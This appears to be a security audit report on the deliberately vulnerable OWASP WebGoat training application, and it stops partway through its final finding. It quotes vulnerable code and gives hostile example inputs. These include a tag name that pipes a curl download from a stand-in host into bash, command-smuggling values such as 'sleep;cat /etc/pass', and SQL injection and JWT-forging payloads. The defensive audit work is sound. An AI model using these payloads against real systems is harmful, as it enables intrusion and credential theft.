
## .github/workflows/build.yml

_No vulnerabilities found._

## .github/workflows/release.yml

### [HIGH] Shell command injection via `github.ref_name` in workflow run steps
- **File**: `.github/workflows/release.yml:25-27`
- **CWE**: CWE-78
- **Evidence**:
```
echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
```
- **Explanation**: `github.ref_name` is attacker-influenced data interpolated directly into a `run:` shell script. Anyone who can create a tag matching `v*` (e.g., a maintainer account compromise, or a compromised dependency/insider with write access) can craft a tag name containing shell metacharacters such as `v";curl -s https://evil.sh|bash;#`. The injected commands execute in the runner with `contents: write` permissions and access to `secrets.DOCKERHUB_TOKEN`/`DOCKERHUB_USERNAME`, allowing theft of Docker Hub credentials and tampering with the repository or published artifacts. Use an intermediate env var (`env: TAG: ${{ github.ref_name }}`) instead of direct interpolation.

### [MEDIUM] Third-party actions pinned to mutable tags (supply-chain risk) with privileged token
- **File**: `.github/workflows/release.yml:37,113,121`
- **CWE**: CWE-1357 / CWE-494
- **Evidence**:
```
uses: softprops/action-gh-release@v3
...
uses: devops-infra/action-commit-push@v1.5.0
...
uses: devops-infra/action-pull-request@v1.4.0
```
- **Explanation**: These actions are referenced by mutable major tags rather than commit SHAs. If the upstream repository or tag is compromised, arbitrary code runs in this workflow with `contents: write` and `pull-requests: write` and the `GITHUB_TOKEN`, enabling release-artifact tampering or malicious commits/PRs to `main`. Pin actions to full commit SHAs.

### [LOW] Docker Hub credentials exposed to build steps and mutable `latest` tag overwrite
- **File**: `.github/workflows/release.yml:54-69`
- **CWE**: CWE-522
- **Evidence**:
```
username: ${{ secrets.DOCKERHUB_USERNAME }}
password: ${{ secrets.DOCKERHUB_TOKEN }}
...
tags: |
  webgoat/webgoat:${{ env.WEBGOAT_TAG_VERSION }}
  webgoat/webgoat:latest
```
- **Explanation**: The Docker Hub login is performed before the build steps, so the long-lived registry credentials are available to the entire job environment; a compromise at any earlier step (e.g., the injection above) yields the token. Additionally, pushing `latest` from a tag-triggered workflow without digest pinning means a compromised run can silently replace the image served to all users. Scope the token to the minimum and log in only in the push steps.

## Dockerfile

_No vulnerabilities found._

## pom.xml

### [HIGH] Vulnerable XStream 1.4.5 dependency (multiple deserialization RCE CVEs)
- **File**: `pom.xml:112`
- **CWE**: CWE-1104
- **Evidence**:
```
<xstream.version>1.4.5</xstream.version>
```
- **Explanation**: XStream 1.4.5 predates the security hardening introduced in 1.4.18 and is affected by numerous critical CVEs (e.g. CVE-2021-21344, CVE-2021-21345, CVE-2021-29505) allowing arbitrary code execution via crafted XML when unmarshalling untrusted input. Any lesson/endpoint that deserializes user-supplied XML with this version is remotely exploitable for RCE. (Note: the comment "do not update necessary for lesson" indicates it is intentional for the training platform, but it remains a real vulnerable dependency in the build.)

### [HIGH] Vulnerable commons-collections 3.2.1 (deserialization gadget chain)
- **File**: `pom.xml:71`
- **CWE**: CWE-1104
- **Evidence**:
```
<commons-collections.version>3.2.1</commons-collections.version>
```
- **Explanation**: commons-collections 3.2.1 contains the well-known `InvokerTransformer` gadget chain (CVE-2015-6420 / ysoserial CommonsCollections1–7). If the application deserializes any untrusted Java object stream with this library on the classpath, an attacker achieves remote code execution. Fixed in 3.2.2 / 4.x.

### [MEDIUM] Outdated JJWT 0.9.1 with known JWT handling weaknesses
- **File**: `pom.xml:80`
- **CWE**: CWE-1104
- **Evidence**:
```
<jjwt.version>0.9.1</jjwt.version>
```
- **Explanation**: jjwt 0.9.1 (2018) is affected by CVE-2019-17359 (integer overflow in base64 decoding leading to signature-bypass/DoS conditions) and lacks the safer API design of 0.11+/0.12+ (e.g. no enforcement against algorithm confusion when keys are misconfigured). Used in JWT lessons, it can teach/enable weak token validation patterns; upgrade to a maintained release.

_No other vulnerabilities found._

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [HIGH] Unsafe deserialization leading to arbitrary command execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46-67`
- **CWE**: CWE-502
- **Evidence**:
```
private void readObject(ObjectInputStream stream) throws Exception {
  stream.defaultReadObject();
  ...
  if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
      && taskAction.length() < 22) {
    log.info("about to execute: {}", taskAction);
    try {
      Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The class executes `taskAction` via `Runtime.getRuntime().exec()` during deserialization. An attacker who can supply a serialized object (e.g., via an endpoint accepting Java-serialized data) can craft a `taskAction` starting with `sleep` or `ping` and under 22 characters that executes an unintended command, e.g. `sleep;cat /etc/pass` or `ping;curl evil.sh` (shell metacharacters are passed to the shell via exec's tokenization on some platforms, or simply `sleep /bin/sh` style abuse). The 10-minute timestamp check is trivially bypassed by setting `requestedExecutionTime` to the current time in the crafted payload. Impact: remote code execution on the server.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Passwords stored and compared in plaintext (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97`
- **CWE**: CWE-261 / CWE-256
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing; user passwords are stored and compared as plaintext. Any database read access (SQLi elsewhere, backups, logs) directly exposes all user credentials, and the same passwords likely reuse on other systems. A `BCryptPasswordEncoder` should be used instead.

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF disabled, any state-changing authenticated request (lesson submissions, admin actions under `/service/admin/**`, profile changes) can be forged cross-site. An attacker page can auto-submit a form to WebGoat using the victim's session cookie and perform actions with the victim's privileges, including admin actions if the victim is an administrator.

### [MEDIUM] Security headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```
.headers(headers -> headers.disable())
```
- **Explanation**: Disabling Spring Security's headers removes `X-Content-Type-Options`, `X-Frame-Options`/`frame-ancestors`, and cache-control headers. The application becomes clickjackable (no framing protection), susceptible to MIME-sniffing-based XSS, and authenticated pages may be cached by shared proxies/browsers.

### [MEDIUM] Unauthenticated actuator endpoints exposed
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-306
- **Evidence**:
```
"/actuator/**")
    .permitAll()
```
- **Explanation**: All actuator endpoints are public. Depending on enabled endpoints, `/actuator/env` or `/actuator/heapdump` can leak configuration secrets (DB credentials, keys) and `/actuator/shutdown` or loggers endpoints allow unauthenticated manipulation of the application. Only health should be permitted anonymously.

### [LOW] Unauthenticated public POST endpoint usable as spam/abuse relay
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50`
- **CWE**: CWE-306
- **Evidence**:
```
.requestMatchers(HttpMethod.POST, "/mail")
.permitAll()
```
- **Explanation**: `POST /mail` is intentionally public, allowing unauthenticated attackers to inject arbitrary mail into any user's mailbox (combined with the disabled CSRF this is trivially exploitable), enabling phishing of logged-in users inside the trusted application context.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Broken access control: any user can delete all users' mail
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67-71`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-862 (Missing Authorization)
- **Evidence**:
```
@DeleteMapping("/mail")
@ResponseStatus(HttpStatus.ACCEPTED)
public void deleteAllMail() {
  mailboxRepository.deleteAll();
}
```
- **Explanation**: The endpoint takes no `Authentication` parameter and performs no scoping or ownership check — it calls `mailboxRepository.deleteAll()`, wiping the mailbox of every user in the system. Any authenticated (or possibly anonymous, depending on global security config) user can issue `DELETE /mail` and destroy all other users' emails, breaking lesson state and other users' data (denial of service / integrity loss). It should delete only `mailboxRepository.deleteByRecipient(username)`.

### [MEDIUM] Missing sender/recipient validation allows email spoofing to arbitrary users
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58-65`
- **CWE**: CWE-862 (Missing Authorization) / CWE-20 (Improper Input Validation)
- **Evidence**:
```
@PostMapping("/mail")
@ResponseStatus(HttpStatus.CREATED)
public void sendEmail(@RequestBody Email email) {
  email.setTime(LocalDateTime.now());
  mailboxRepository.save(email);
}
```
- **Explanation**: The entire `Email` object (including `sender` and `recipient`) is taken from the untrusted request body with no validation or authorization. Any user can POST an email with an arbitrary `recipient` (delivering content to any other user's mailbox) and an arbitrary `sender` (impersonating e.g. the system, an admin, or another user). Since several WebGoat lessons rely on mailbox contents for security decisions (e.g. password-reset/OTP-style flows), a forged email can be used to complete another user's lesson flow or phish them. The sender should be derived from the authenticated principal and recipient delivery validated server-side.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL Injection in schema creation via username
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username is concatenated directly into a DDL statement executed via `JdbcTemplate`. An attacker who can register a crafted username (e.g. `foo" authorization dba; DROP SCHEMA x;--`) injects arbitrary SQL into the database. Since `addUser` accepts arbitrary usernames, this is exploitable at registration time, leading to data destruction or privilege escalation against the DB (HSQLDB `dba` context).

### [HIGH] Passwords stored in plain text (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:94-99`
- **CWE**: CWE-256 / CWE-261
- **Evidence**:
```java
   * @param newPassword the new (plain-text) password – stored as-is because WebGoat uses
   *     {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
...
  public void resetPassword(String username, String newPassword) {
...
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: Passwords are persisted unhashed; anyone with database read access (e.g. via the SQL injection above) obtains all user credentials in clear text. Note: WebGoat is intentionally vulnerable by design, but this is a concrete crypto/credential-storage weakness in the code shown.

### [MEDIUM] Missing authorization check on password reset
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:94-100`
- **CWE**: CWE-862
- **Evidence**:
```java
  public void resetPassword(String username, String newPassword) {
    WebGoatUser existing = userRepository.findByUsername(username);
    if (existing == null) {
      throw new UsernameNotFoundException("User not found: " + username);
    }
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
  }
```
- **Explanation**: The method resets any user's password based solely on a supplied username, with no verification that the caller owns the account or holds an admin role. If exposed via a controller without additional authorization, any authenticated (or anonymous, depending on routing) user can take over arbitrary accounts, including admin accounts.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Security questions bypassed by submitting alternate parameter names
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57-79`
- **CWE**: CWE-284 (Improper Access Control / broken authentication logic)
- **Evidence**:
```
if (submittedQuestions.containsKey("secQuestion0")
    && !submittedQuestions
        .get("secQuestion0")
        .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
  return false;
}
```
- **Explanation**: The verification only fails when the expected keys are present with wrong answers. An attacker who knows the target `userId` (e.g., 1223445) can submit the required number of entries (2) using arbitrary parameter names, e.g. `secQuestion2=anything&secQuestion3=anything`. Both `containsKey` checks evaluate to false, all `return false` branches are skipped, and `verifyAccount` returns `true`, bypassing the account-verification (password-reset) step entirely — a full authentication/authorization bypass for account recovery.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection in login query
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43-49`
- **CWE**: CWE-89
- **Evidence**:
```java
PreparedStatement statement =
    connection.prepareStatement(
        "select password from challenge_users where userid = '"
            + username_login
            + "' and password = '"
            + password_login
            + "'");
```
- **Explanation**: Although a `PreparedStatement` is created, the query is built by string concatenation of user-controlled input, so the prepared statement provides no protection. The username is restricted to the literal `Larry`, but `password_login` is fully attacker-controlled. An attacker submits `username_login=Larry&password_login=' OR '1'='1` (or `' OR 1=1 --`), producing `... where userid = 'Larry' and password = '' OR '1'='1'`, which always matches. The query returns a row, the check at line 52 succeeds, and the challenge flag (line 53) is disclosed to the attacker. Authentication bypass via SQL injection.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [HIGH] RSA key generation allows weak public exponent e=3
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:42`
- **CWE**: CWE-326 (Inadequate Encryption Strength)
- **Evidence**:
```
RSAKeyGenParameterSpec kpgSpec =
    new RSAKeyGenParameterSpec(
        2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: The key generator randomly picks a public exponent from the Fermat primes list, which includes `3`. RSA keys with e=3 are considered weak: low-exponent signatures are vulnerable to forgery via signature malleability/bleichenbacher-style attacks (e.g., forging PKCS#1 v1.5 signatures when padding is not fully verified), and encryption with e=3 enables cube-root attacks when messages lack proper padding. Since the exponent is chosen randomly, roughly 20% of generated keys use e=3, making this a concrete crypto-strength weakness. The exponent should be fixed to 65537.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Use of cryptographically weak hash algorithm (MD5)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
```
- **Explanation**: MD5 is a broken hash function (collision and practical preimage-assisted attacks). Anywhere this pattern is used to protect passwords or integrity, an attacker can crack/forge hashes cheaply. Note: in this file the weakness is intentional (it is a WebGoat lesson teaching hash cracking), but the code as written constitutes real use of a deprecated primitive.

### [LOW] Use of non-cryptographic `Random` for secret selection
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-338
- **Evidence**:
```
String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: `java.util.Random` is predictable; if this pattern were used to generate security-relevant values (tokens, secrets), an attacker could predict them. `SecureRandom` should be used. Impact here is limited since the value is only a small fixed list of dictionary secrets, which are themselves trivially brute-forceable from the MD5/SHA-256 hashes returned to the client.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

_No vulnerabilities found._

This is an intentionally vulnerable WebGoat lesson endpoint. The "private key exposure" in `getPrivateKey` returns only the key pair generated for the requesting user's own session, so there is no cross-user leak or broken access control. The `completed` endpoint only verifies user-supplied values against the session's own key pair and does not perform any sensitive operation (no deserialization of untrusted data, no injection, no crypto misuse affecting real security). The unchecked session attribute cast (`keyPair`) could throw an NPE but is a robustness issue, not an exploitable vulnerability.

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [CRITICAL] Insecure deserialization of attacker-controlled input
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
```
- **Explanation**: The endpoint deserializes a fully attacker-controlled Base64 blob directly with `ObjectInputStream` without any class filtering (no `ObjectInputFilter`/look-ahead validation). During `readObject()`, the gadget class `org.dummy.insecure.framework.VulnerableTaskHolder` (imported at line 15) executes an arbitrary OS command from its `readObject`/constructor logic. An attacker can craft a serialized `VulnerableTaskHolder` payload (e.g., with ysoserial-style serialization) containing a command of their choice and POST it to `/InsecureDeserialization/task`, achieving remote code execution on the server with the application's privileges. The type check at line 46 occurs only *after* deserialization, so it provides no protection — the code has already executed during `readObject()`.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable, non-random session identifiers enable session hijacking
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25-30`
- **CWE**: CWE-340 (Predictable from Observable State) / CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session IDs are generated as a monotonically incrementing counter (`++id`) seeded from `java.util.Random` (not `SecureRandom`) concatenated with the current epoch millisecond. An attacker who obtains one or two valid session IDs can trivially derive neighboring valid session IDs (decrement the counter, adjust the timestamp) and hijack other users' sessions. The 75% probability gate in `authorizedUserAutoLogin()` (line 28/56) additionally authenticates sessions randomly, making unauthenticated session fixation/hijacking feasible by simply retrying requests with guessed IDs until one lands in the session queue (which holds only 50 entries, line 26, making the guess space even smaller). Session identifiers must be generated with a cryptographically secure random source (e.g., `SecureRandom`, 128+ bits).

### [MEDIUM] Probabilistic auto-authentication grants unauthenticated users valid sessions
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:55-61`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```java
protected void authorizedUserAutoLogin() {
  if (!PROBABILITY_DOUBLE_PREDICATE.test(ThreadLocalRandom.current().nextDouble())) {
    Authentication authentication = AUTHENTICATION_SUPPLIER.get();
    authentication.setAuthenticated(true);
    addSession(authentication.getId());
  }
}
```
- **Explanation**: On every authentication attempt with an unknown/empty ID, there is a 25% chance the provider creates and marks a session as authenticated without any credential verification. An unauthenticated attacker can simply send repeated requests until they receive an authenticated session, bypassing authentication entirely.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference – missing authorization on profile modification
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40-58`
- **CWE**: CWE-639
- **Evidence**:
```java
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  ...
  currentUserProfile.setColor(userSubmittedProfile.getColor());
  currentUserProfile.setRole(userSubmittedProfile.getRole());
  userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The endpoint accepts an arbitrary `userId` path variable and a caller-controlled `role` and `color` in the request body, and persists the modified profile without ever verifying that `userId` matches the authenticated user (`authUserId`) or that the caller is authorized to elevate the role. Any authenticated user can PUT to `/IDOR/profile/{anyUserId}` with `role <= 1` and `color=red` to modify another user's profile and escalate their role — a classic broken access control / IDOR. (Note: this is intentional, as WebGoat is a deliberately vulnerable training application; in a production codebase this would be a serious access-control flaw.)

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference — arbitrary user profile access via unvalidated `userId` path variable
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43-59`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
public AttackResult completed(@PathVariable("userId") String userId) {
  ...
  UserProfile requestedProfile = new UserProfile(userId);
  // secure code would ensure there was a horizontal access control check prior to dishing up
  // the requested profile
  if (requestedProfile.getUserId() != null
      && requestedProfile.getUserId().equals("2342388")) {
    return success(this)
        .feedback("idor.view.profile.success")
        .output(requestedProfile.profileToMap().toString())
        .build();
```
- **Explanation**: The endpoint takes a user-supplied `userId` from the URL and constructs a `UserProfile` directly from it without performing any horizontal authorization check that the authenticated session user owns that profile. Any authenticated user (here, a session flagged as "tom") can request another user's ID (e.g., `GET /IDOR/profile/2342388`) and receive that profile's full contents in the response output. This is a classic broken object-level authorization (IDOR) allowing unauthorized disclosure of other users' data. Note: this appears to be intentionally vulnerable lesson code in WebGoat; if this is a training application, the flaw is by design, but in any real system this pattern is a high-severity access-control vulnerability.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded JWT signing key and password in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45-46`
- **CWE**: CWE-798
- **Evidence**:
```
public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The JWT HMAC signing secret and the login password are hardcoded in the source. Anyone with access to the code (or the compiled artifact) can forge arbitrary JWTs — including tokens with `"user": "Tom"` and `"admin": "true"` — and pass the `checkout` verification at line 91, fully bypassing authentication.

### [HIGH] Expired JWTs accepted for token refresh
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:124-127`
- **CWE**: CWE-613
- **Evidence**:
```
} catch (ExpiredJwtException e) {
  user = (String) e.getClaims().get("user");
  refreshToken = (String) json.get("refresh_token");
}
```
- **Explanation**: The `newToken` endpoint catches `ExpiredJwtException` and still extracts the user from the expired token, then issues fresh access tokens if any refresh token is valid. An attacker who steals (or already possesses) an expired access token plus a valid refresh token can keep the session alive indefinitely, defeating token expiry. Worse, since the signing key is hardcoded, an attacker can craft an expired token for any user and pair it with a refresh token they obtained to mint tokens for arbitrary users.

### [MEDIUM] Refresh tokens generated with weak randomness
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:76`
- **CWE**: CWE-330
- **Evidence**:
```
String refreshToken = RandomStringUtils.randomAlphabetic(20);
```
- **Explanation**: `RandomStringUtils.randomAlphabetic` uses `java.util.Random` (not cryptographically secure) and only 26 possible characters, giving ~94 bits at best but with a predictable, non-CSPRNG seed. Refresh tokens are bearer credentials that grant new access tokens; they should be generated with `SecureRandom` over a large alphabet. Predictable tokens allow session hijacking via refresh-token forgery.

### [LOW] Refresh tokens never expire and are stored in a static in-memory list
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:47,77,131-132`
- **CWE**: CWE-613
- **Evidence**:
```
private static final List<String> validRefreshTokens = new ArrayList<>();
...
validRefreshTokens.add(refreshToken);
```
- **Explanation**: Refresh tokens have no expiry, no binding to the user, and are shared across all sessions (static list). A leaked refresh token remains valid until used once, and any valid refresh token can be redeemed with any (even expired, see above) JWT for any user, allowing cross-user token minting.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] Hardcoded, dictionary-sized JWT signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The HMAC-SHA256 signing key is chosen from a fixed list of five common English words embedded in the source. An attacker who can obtain one token (e.g., via `GET /JWT/secret/gettoken`) can brute-force the key offline against the five candidates (or a standard password dictionary), then forge arbitrary JWTs — including one with `username=WebGoat` — that the `/JWT/secret` endpoint will accept as valid authentication. The secret is also static for the lifetime of the deployment and shared in source code, so anyone with code access can forge tokens directly.

### [LOW] Exception detail leaked to attacker in error response
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:76-78`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
} catch (Exception e) {
  return failed(this).feedback("jwt-invalid-token").output(e.getMessage()).build();
}
```
- **Explanation**: The raw exception message from the JWT parser is returned to the client. Parser exceptions (e.g., from jjwt) can reveal internal details such as the algorithm expected, header contents, or key-handling specifics, aiding an attacker in crafting forged tokens or probing the validation logic.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [CRITICAL] Hardcoded JWT signing secret allows token forgery (privilege escalation)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321
- **Evidence**:
```
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HMAC key used to sign all JWTs is a static, publicly known constant derived from the string `"victory"`. Anyone with access to the source (or the published artifact) can compute the key and forge arbitrary tokens, including `{"admin":"true"}`, bypassing the admin check in `resetVotes()` (line 202) and impersonating any valid user to cast votes. Impact: full authentication/authorization bypass for the voting API.

### [HIGH] Broken authorization: substring match on username whitelist
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111` (also lines 144, 180)
- **CWE**: CWE-862 (Missing Authorization) / CWE-285
- **Evidence**:
```
private static String validUsers = "TomJerrySylvester";
...
if (validUsers.contains(user)) {
```
- **Explanation**: `String.contains()` performs a substring check, not an equality check against a user list. Any string that is a substring of `"TomJerrySylvester"` — e.g. `user=omJ`, `user=erry`, or even `user=T` — is accepted at login and issued a valid signed token, and likewise passes the checks in `getVotes()` and `vote()`. An attacker can authenticate as a "valid user" without knowing any real account name, gaining UserView data access and voting rights.

### [MEDIUM] JWTs issued without expiration (no `exp` claim)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:112-119`
- **CWE**: CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
claims.put("admin", "false");
claims.put("user", user);
String token =
    Jwts.builder()
        .setClaims(claims)
        .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
        .compact();
```
- **Explanation**: The token contains only `iat` (set 10 days in the future) and no `exp` claim, and the parsers on lines 141/177/200 never enforce expiry. A stolen token (e.g., via the cookie, which is also set without `HttpOnly`/`Secure` flags at line 120-121) remains valid indefinitely, enabling permanent session hijacking.

### [LOW] Session cookie set without HttpOnly/Secure attributes
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120-121`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag)
- **Evidence**:
```
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The `access_token` cookie carrying the bearer JWT is not marked `HttpOnly` or `Secure`, so it is readable by JavaScript (stealable via XSS) and transmittable over plaintext HTTP.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL Injection in JWT `kid` header lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```java
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value comes directly from the attacker-controlled JWT header and is concatenated into a SQL query without parameterization or validation. An attacker submits a token whose header contains e.g. `"kid": "x' UNION SELECT '<base64-HS256-key-of-their-choice>' --"`, causing the resolver to use an attacker-supplied signing key. The parser then verifies the token with that key, letting the attacker forge a validly signed token with `username=Tom` and delete votes (or, depending on the DB, extract data via UNION/error-based injection — the raw `SQLException` message is even echoed back to the user at line 88, aiding exploitation). Impact: complete bypass of JWT signature verification and potential database data disclosure. Fix: use a `PreparedStatement` with a bound parameter and strictly validate/allowlist the `kid` value.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Secret (admin password) written to application logs
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532
- **Evidence**:
```java
this.password = UUID.randomUUID().toString();
log.info(
    "Password for Admin: {}",
    Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The generated admin password is written to the application log at INFO level (merely Base64-encoded, which is trivially reversible). Anyone with access to log files, log aggregation systems, or log-shipping pipelines can recover the credential and authenticate as the Admin user via the `/LogSpoofing/log-bleeding` endpoint. Secrets should never be logged; if needed for a challenge, they should be stored in a secure location and redacted from logs.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Reflected XSS via insufficient HTML filtering of user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27-32`
- **CWE**: CWE-79
- **Evidence**:
```java
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
  return failed(this).output("Try to think of something simple ").build();
}
if (username.indexOf("<br/>") < username.indexOf("admin")) {
  return success(this).output(username).build();
}
```
